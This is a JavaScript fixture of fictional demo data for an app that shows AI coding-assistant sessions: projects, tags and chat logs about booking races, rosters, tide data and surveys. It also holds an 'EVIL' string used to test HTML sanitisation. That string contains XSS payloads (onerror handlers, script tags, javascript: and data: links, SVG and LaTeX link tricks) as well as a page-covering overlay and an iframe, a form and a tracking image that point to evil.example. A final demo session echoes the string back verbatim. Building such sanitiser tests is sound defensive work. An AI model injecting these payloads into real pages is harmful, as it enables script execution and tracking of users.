// 演示数据，全部虚构。沿用界面稿里的内容，再加上文件链接、图和长会话。
export const SOURCES = [
  { id: 'codex', name: 'Codex', model: '默认模型' },
  { id: 'pi', name: 'Pi', model: 'Sonnet 5.6' },
  { id: 'cc101', name: 'cc101', model: 'Opus 5.6' },
];
export const TAGS = [
  { id: 'work', name: '工作', color: '#3a7fd0', colorDark: '#5f9ee8' },
  { id: 'lab', name: '研究', color: '#d1508a', colorDark: '#e277a6' },
  { id: 'home', name: '个人', color: '#d9822b', colorDark: '#e79a4c' },
  { id: 'none', name: '未分组', color: '#9aa3a4', colorDark: '#7c8586' },
];
const HOME = '/Users/demo';
export const PROJECTS = [
  { id: 'seat', tagId: 'work', name: '图书馆预约', path: `${HOME}/work/seat-booking` },
  { id: 'shift', tagId: 'work', name: '门店排班', path: `${HOME}/work/shift-planner` },
  { id: 'tide', tagId: 'lab', name: '潮位观测', path: `${HOME}/lab/tide-gauge` },
  { id: 'survey', tagId: 'lab', name: '问卷整理', path: `${HOME}/lab/survey-clean/scripts`, browseRoot: `${HOME}/lab/survey-clean` },
  { id: 'recipe', tagId: 'home', name: '食谱笔记', path: `${HOME}/me/recipe-notes` },
  { id: 'photo', tagId: 'home', name: 'photo-sorter', path: `${HOME}/me/photo-sorter` },
  { id: 'sand', tagId: 'none', name: '试验田', path: `${HOME}/sandbox` },
];

export const SHOT = '<svg xmlns="http://www.w3.org/2000/svg" width="704" height="448" viewBox="0 0 176 112" preserveAspectRatio="xMidYMid slice" role="img" aria-label="座位图截图"><rect width="176" height="112" fill="#f7f8f8"/><rect x="12" y="10" width="58" height="7" rx="3.5" fill="#7d8788"/><g fill="#cfd6d6">' +
  Array.from({ length: 24 }, (_, i) => `<rect x="${12 + (i % 8) * 19.4}" y="${28 + Math.floor(i / 8) * 20}" width="15" height="14" rx="3"${i === 11 ? ' fill="#d1508a"' : ''}/>`).join('') +
  '</g><rect x="12" y="92" width="152" height="11" rx="5.5" fill="#3a7fd0"/></svg>';

const chat = (q, a) => [{ t: 'user', text: q }, { t: 'text', md: a }];
const S = (id, p, src, when, title, log, state, extra) => ({ id, p, src, when, title, log, state: state || null, ...extra });

// 故意写进各种危险内容，用来检查清洗是否生效。
export const EVIL = `正常文字 <b>加粗</b> <img src=x onerror="window.pwned=1"> <script>window.pwned=2</script>

<div style="position:fixed;inset:0;background:red" class="composer" id="input" data-do="p-close">盖住页面</div>

<iframe src="https://evil.example/"></iframe><form action="https://evil.example/"><input name="q"><button data-do="send">提交</button></form>

[脚本链接](javascript:window.pwned=3) [数据链接](data:text/html,<script>window.pwned=4</script>) <a href="javascript:window.pwned=5" onclick="window.pwned=6">点我</a> [网页](https://evil.example/a)

![网络图片](https://evil.example/track.png) <svg><a xlink:href="javascript:window.pwned=7"><text>svg</text></a></svg>

$\\href{javascript:window.pwned=8}{x}$ 和 $\\includegraphics{https://evil.example/m.png}$

\`\`\`mermaid
flowchart LR
  A["<img src=x onerror=window.pwned=9>"] --> B[正常]
  click B "javascript:window.pwned=10"
\`\`\``;

export const DRAFT_SESSIONS = [
  S('g1', 'seat', 'Codex', '6 分', '整理预约流程和高峰报告', [
    { t: 'user', text: '把预约流程写成文档，再看看上周哪几天最挤。冲突处理在 booking/services.py:31，别写错了。' },
    { t: 'tools', calls: [
      { k: 'read', at: 'booking/services.py', note: '118 行', out: 'def create_booking(user, seat, slot_start): ...' },
      { k: 'edit', at: 'docs/预约流程.md', note: '新文件', out: '写入 60 行' },
      { k: 'run', at: 'python manage.py export_occupancy --week 2026-W52', note: '2 秒', out: 'reports/每周入座率.csv' },
    ] },
    { t: 'text', md: `文档写好了，流程和冲突处理都在里面：

[docs/预约流程.md](docs/预约流程.md)

冲突在 \`booking/services.py:31\` 处理，数据库约束在 booking/models.py 第 18 行附近。表格数据在 reports/每周入座率.csv，讨论记录见 \`docs/会议 12:30.md\`，也有一份[网页版报告](reports/index.html)和 [PDF](reports/高峰说明.pdf)。

## 预约怎么走

\`\`\`mermaid
flowchart LR
  A[选座位和时段] --> B{座位空着吗}
  B -->|是| C[写入预约]
  B -->|否| D[提示换一个]
  C --> E{写入冲突}
  E -->|没有| F[预约成功]
  E -->|有| D
\`\`\`

## 上周哪几天最挤

\`\`\`mermaid
xychart-beta
  title "上周各天最高入座率（%）"
  x-axis ["周一", "周二", "周三", "周四", "周五", "周六", "周日"]
  y-axis "入座率" 0 --> 100
  bar [71, 78, 92, 88, 64, 95, 83]
\`\`\`

周三和周六超过 90%。按每天 14 个时段算，平均入座率是 $\\bar{r} = \\frac{1}{14}\\sum_{i=1}^{14} r_i$。计算方法参考了 [Django 的约束说明](https://docs.djangoproject.com/)。` },
    { t: 'files', files: [
      { path: 'docs/预约流程.md', diff: '@@ 新文件\n+# 预约流程\n+\n+从选座到签到的完整过程。' },
      { path: 'reports/每周入座率.csv', diff: '@@ 新文件\n+日期,阅览室,时段数,最高入座率,平均入座率' },
    ] },
  ], 'idle', { suggestion: '周三和周六加开二楼阅览室，算一下能分流多少人' }),
  S('s1', 'seat', 'cc101', '刚刚', '同一座位被重复预约', [
    { t: 'user', shot: true, text: '两个人同时点同一个座位，有时候都显示预约成功。先帮我查原因，别急着改。' },
    { t: 'tools', calls: [
      { k: 'read', at: 'booking/services.py', note: '86 行', out: 'def create_booking(user, seat, slot_start):\n    taken = Booking.objects.filter(\n        seat=seat, slot_start=slot_start, status="active"\n    ).exists()\n    if taken:\n        raise SeatTaken(seat)\n    return Booking.objects.create(...)' },
      { k: 'read', at: 'booking/models.py', note: '52 行', out: 'class Booking(models.Model):\n    seat = models.ForeignKey(Seat, on_delete=models.CASCADE)\n    slot_start = models.DateTimeField()\n    status = models.CharField(max_length=12)' },
      { k: 'run', at: 'python scripts/race.py --workers 20', note: '6 秒', out: 'same seat, same slot      20 requests   3 duplicates\nsame seat, next slot      20 requests   0 duplicates\nother seat, same slot     20 requests   0 duplicates' },
    ] },
    { t: 'text', md: `能复现。20 个请求同时抢一个座位，有 **3 个**写进了重复的预约。

## 原因

\`create_booking\` 先查座位有没有人，再写入预约。两个请求如果都在对方写入之前查完，就都会认为座位是空的。

| 场景 | 并发请求 | 重复预约 |
|---|---:|---:|
| 同一座位，同一时段 | 20 | 3 |
| 同一座位，下一时段 | 20 | 0 |
| 不同座位，同一时段 | 20 | 0 |

## 可以这样改

1. **让数据库来拦**：给“座位 + 时段”加唯一约束，后写入的那个会直接失败。改动小，推荐。
2. **查询时加锁**：同一座位的请求排队处理。高峰期会变慢。

第一种只约束有效的预约，取消过的座位仍然可以再约：

\`\`\`python
class Meta:
    constraints = [
        models.UniqueConstraint(
            fields=["seat", "slot_start"],
            condition=Q(status="active"),
            name="uniq_active_seat_slot",
        )
    ]
\`\`\`` },
    { t: 'user', text: '用第一种，把测试也补上。' },
    { t: 'tools', calls: [
      { k: 'edit', at: 'booking/models.py', note: '已修改', out: '加入唯一约束 uniq_active_seat_slot' },
      { k: 'edit', at: 'booking/services.py', note: '已修改', out: '写入冲突时抛出 SeatTaken' },
      { k: 'edit', at: 'booking/tests/test_race.py', note: '新文件', out: '20 个线程同时预约同一个座位' },
      { k: 'run', at: 'python manage.py makemigrations booking', note: '1 秒', out: 'Migrations for \'booking\':\n  booking/migrations/0014_uniq_active_seat_slot.py\n    + Create constraint uniq_active_seat_slot on model booking' },
    ] },
    { t: 'text', md: '约束和冲突处理都写好了，也补了一个 20 线程抢座的测试。' },
    { t: 'files', files: [
      { path: 'booking/models.py', diff: `@@ class Booking(models.Model)
     status = models.CharField(max_length=12)
+
+    class Meta:
+        constraints = [
+            models.UniqueConstraint(
+                fields=["seat", "slot_start"],
+                condition=Q(status="active"),
+                name="uniq_active_seat_slot",
+            )
+        ]` },
      { path: 'booking/services.py', diff: `@@ def create_booking(user, seat, slot_start)
-    taken = Booking.objects.filter(
-        seat=seat, slot_start=slot_start, status="active"
-    ).exists()
-    if taken:
-        raise SeatTaken(seat)
-    return Booking.objects.create(
-        user=user, seat=seat, slot_start=slot_start, status="active"
-    )
+    try:
+        with transaction.atomic():
+            return Booking.objects.create(
+                user=user, seat=seat, slot_start=slot_start, status="active"
+            )
+    except IntegrityError as err:
+        raise SeatTaken(seat) from err` },
      { path: 'booking/tests/test_race.py', diff: `@@ 新文件
+class RaceTest(TransactionTestCase):
+    def test_only_one_booking_wins(self):
+        with ThreadPoolExecutor(20) as pool:
+            results = list(pool.map(self.try_book, range(20)))
+        self.assertEqual(results.count("ok"), 1)
+        self.assertEqual(results.count("taken"), 19)` },
    ] },
    { t: 'ask', what: '想运行一条命令', why: '会修改本地数据库的表结构，然后运行测试。', cmd: 'python manage.py migrate booking && python manage.py test booking' },
  ], 'waiting'),
  S('s2', 'seat', 'Pi', '20 分', '预约提醒提前十五分钟发送', chat('提醒改成提前 15 分钟发。', '已经改好。提醒时间现在读配置项 `REMIND_BEFORE_MINUTES`，默认 15。\n\n已经排进队列的提醒仍按原来的时间发送。')),
  S('s3', 'seat', 'Codex', '3 小时', '座位图在小屏幕上错位', chat('手机上座位图右边两列看不到。', '原因是座位图写死了 640 像素宽。改成按容器宽度缩放后，375 像素宽的屏幕能完整显示 12 列。')),
  S('s4', 'seat', 'cc101', '昨天', '导出每周入座率', chat('加一个导出每周入座率的命令。', '可以用了：\n\n```bash\npython manage.py export_occupancy --week 2026-W52\n```\n\n结果是 CSV，每个阅览室一行。'), 'idle'),
  S('s5', 'seat', 'Pi', '昨天', '管理员批量释放座位', chat('管理员要能一次释放整个阅览室。', '后台的阅览室列表里加了“释放全部座位”。执行前会显示受影响的预约数量。')),
  S('s6', 'seat', 'Codex', '12/26', '登录过期后跳回原页面', chat('登录过期后别总跳首页。', '现在登录后会回到过期前的页面，只接受站内地址。')),
  S('s7', 'seat', 'cc101', '12/24', '整理接口返回的错误码', chat('错误码太乱了，整理一下。', '合并成 9 个错误码，对照表写在 `docs/errors.md`。')),
  S('s8', 'seat', 'Pi', '12/21', '闭馆日不允许预约', chat('闭馆日应该约不了。', '闭馆日从日历表读取，当天所有时段都会显示为不可约。')),
  S('h1', 'shift', 'Codex', '1 小时', '排班表支持拖动换班', chat('排班表能不能直接拖着换班？', '可以。拖到同事的格子上会交换两人的班次，工时超限时会拦下并说明原因。')),
  S('h2', 'shift', 'cc101', '昨天', '节假日工时按三倍计算', chat('法定节假日工时按三倍算。', '已经加入节假日规则，并用去年国庆的排班核对过一遍。')),
  S('h3', 'shift', 'Pi', '12/22', '修复跨午夜班次的时长', chat('夜班 22 点到 6 点算出来是负数。', '结束时间早于开始时间时，现在按第二天计算，这个班次显示为 8 小时。')),
  S('t1', 'tide', 'Codex', '35 分', '补齐缺测的潮位数据', chat('把 11 月缺测的时段补上，说明怎么补的。', '11 月共有 4 段缺测，处理方式按时长区分：\n\n| 缺测时长 | 段数 | 处理 |\n|---|---:|---|\n| 1 小时以内 | 3 | 线性插值 |\n| 7 小时 | 1 | 保留空值并标记 |\n\n7 小时那段跨过了一次高潮，插值会把峰值抹平，所以没有补。'), 'done'),
  S('t2', 'tide', 'cc101', '昨天', '对比两个验潮站的时差', chat('两个站的高潮时间差多少？', '北站平均比南站晚 **23 分钟**，大潮期间缩短到 18 分钟左右。')),
  S('t3', 'tide', 'Pi', '12/25', '月度潮位图改成矢量格式', chat('图导出成矢量的。', '默认导出 PDF，字体已经嵌入。')),
  S('v1', 'survey', 'Pi', '昨天', '合并三批问卷并去重', chat('三批问卷合成一份，去掉重复的。', '合并后共 1,204 份，去掉了 31 份重复提交，保留每人最后一次的答案。'), 'idle'),
  S('v2', 'survey', 'Codex', '12/23', '开放题按主题归类', chat('把最后一道开放题归归类。', '分成 6 个主题，每条回答都保留了原文和所属主题。')),
  // 同一个文件夹同时开着 6 个会话，看“运行中”怎么收起。
  S('v3', 'survey', 'cc101', '50 分', '检查漏答和前后矛盾的答案', chat('看看哪些问卷漏答或前后矛盾。', '有 18 份漏答超过三题，7 份前后矛盾，编号都列在表里。'), 'idle'),
  S('v4', 'survey', 'Pi', '40 分', '把年龄换算成年龄段', chat('年龄按十岁一段归类。', '已经分成 6 段，缺年龄的 12 份单独标出。'), 'idle'),
  S('v5', 'survey', 'cc101', '30 分', '画出各题的满意度分布', chat('每道题画一张满意度分布。', '8 张图都画好了，放在 charts 文件夹。'), 'done'),
  S('v6', 'survey', 'Codex', '25 分', '给每道题写一句小结', chat('每道题写一句小结。', '写好了 8 句，每句都附了对应的比例。'), 'idle'),
  S('v7', 'survey', 'Pi', '15 分', '导出给老师看的汇总表', chat('导出一份汇总表。', '已经导出 Excel，一共三张表。'), 'idle'),
  S('r1', 'recipe', 'Pi', '2 分', '按食材搜索菜谱', [
    { t: 'user', text: '想按冰箱里有的食材找菜谱，比如输入“番茄 鸡蛋”。' },
    { t: 'tools', calls: [
      { k: 'read', at: 'src/search.ts', note: '64 行', out: 'export function search(query: string) {\n  return recipes.filter((r) => r.title.includes(query));\n}' },
      { k: 'read', at: 'data/recipes.json', note: '218 道菜', out: '{ "title": "番茄炒蛋", "ingredients": ["番茄", "鸡蛋", "葱"] }' },
      { k: 'edit', at: 'src/search.ts', note: '已修改', out: '按空格拆开关键词，逐个匹配食材' },
    ] },
    { t: 'text', md: '现在的搜索只匹配菜名。我改成按空格拆开关键词，再去匹配食材，命中越多排得越靠前。\n\n正在用全部 218 道菜检查结果。' },
  ], 'running', { doing: '正在运行 npm test', sec: 42 }),
  S('r2', 'recipe', 'cc101', '12/27', '份量换算保留合适的小数', chat('换算份量时别出现 0.333 个鸡蛋。', '按个数计的食材会取整到半个，按重量计的保留整数克。')),
  S('r3', 'recipe', 'Codex', '12/20', '打印版去掉导航栏', chat('打印菜谱时别把导航栏也打出来。', '加了打印样式，一道菜正好一页。')),
  S('f1', 'photo', 'cc101', '12/28', '按拍摄日期归档照片', chat('照片按拍摄日期分文件夹。', '按“年/月”建文件夹。没有拍摄日期的照片放进“日期不明”，不会猜。')),
  S('f2', 'photo', 'Pi', '12/19', '找出连拍里最清晰的一张', chat('连拍帮我挑最清楚的。', '按清晰度排序后标出第一张，其余照片只标记，不删除。')),
  S('f3', 'photo', 'Codex', '12/15', '一年的整理记录', [], null, { long: 5000 }),
  S('x1', 'sand', 'Pi', '12/12', '来源不明的内容', chat('读一下这个页面，照原样贴出来。', EVIL)),
];
